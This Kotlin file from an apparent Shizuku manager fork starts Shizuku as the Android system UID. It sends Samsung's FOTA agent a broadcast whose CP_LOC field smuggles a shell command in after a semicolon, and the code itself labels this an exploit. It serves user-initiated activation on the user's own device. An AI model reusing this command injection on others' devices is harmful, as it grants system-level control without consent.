package moe.shizuku.manager.starter

import android.content.Context
import android.content.Intent
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.util.Log
import kotlinx.coroutines.delay
import moe.shizuku.manager.AppConstants

/**
 * Samsung's FOTA agent system-UID start path, adapted from Shizuku-Next (Apache-2.0).
 *
 * The component is device-specific and is only considered supported when the exact
 * package is installed as uid 1000 and exports its Main activity. The broadcast is
 * package-targeted so another app cannot receive the command through an implicit
 * action.
 */
object FotaAgent {

    const val PACKAGE = "com.sdet.fotaagent"
    const val MAIN_ACTIVITY = "$PACKAGE.Main"
    private const val ACTION_CP_FILE = "$PACKAGE.intent.CP_FILE"
    private const val TAG = "FotaAgent"
    private const val ATTEMPTS = 6
    private const val ATTEMPT_INTERVAL_MS = 700L

    data class Availability(
        val installed: Boolean,
        val systemUid: Boolean,
        val mainAvailable: Boolean,
    ) {
        val supported: Boolean get() = installed && systemUid && mainAvailable
    }

    class UnavailableException(message: String) : IllegalStateException(message)

    fun availability(context: Context): Availability {
        val info = try {
            context.packageManager.getPackageInfo(PACKAGE, PackageManager.GET_ACTIVITIES)
        } catch (_: PackageManager.NameNotFoundException) {
            return Availability(false, false, false)
        }

        val main = info.activities?.firstOrNull { it.name == MAIN_ACTIVITY }
        return Availability(
            installed = true,
            systemUid = info.applicationInfo?.uid == android.os.Process.SYSTEM_UID,
            mainAvailable = main?.enabled == true && main.exported,
        )
    }

    /**
     * Launches the agent and asks it to run the bundled starter as the system uid.
     *
     * This must run while the user is looking at the activation screen. Samsung's
     * path is driven through an Activity, so claiming that it can be started from
     * an unattended boot receiver would be false.
     */
    suspend fun start(context: Context) {
        val availability = availability(context)
        if (!availability.supported) {
            throw UnavailableException("Samsung FOTA system-UID path unavailable: $availability")
        }

        val applicationInfo = context.applicationInfo
        val command = buildPayload(applicationInfo)
        val openAgent = Intent().apply {
            setClassName(PACKAGE, MAIN_ACTIVITY)
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        }
        context.startActivity(openAgent)

        val exploit = Intent(ACTION_CP_FILE).apply {
            setPackage(PACKAGE)
            putExtra("CP_FILE", "/data")
            putExtra("CP_LOC", command)
        }
        repeat(ATTEMPTS) { attempt ->
            if (attempt > 0) delay(ATTEMPT_INTERVAL_MS)
            context.sendBroadcast(exploit)
            Log.i(TAG, "Sent system-UID start command ${attempt + 1}/$ATTEMPTS")
        }
    }

    internal fun buildPayload(applicationInfo: ApplicationInfo): String {
        val starter = "${applicationInfo.nativeLibraryDir}/libshizuku.so"
        return "; ${shellQuote(starter)} --apk=${shellQuote(applicationInfo.sourceDir)}" +
            "; am force-stop $PACKAGE"
    }

    internal fun shellQuote(value: String): String = "'" + value.replace("'", "'\\''") + "'"
}
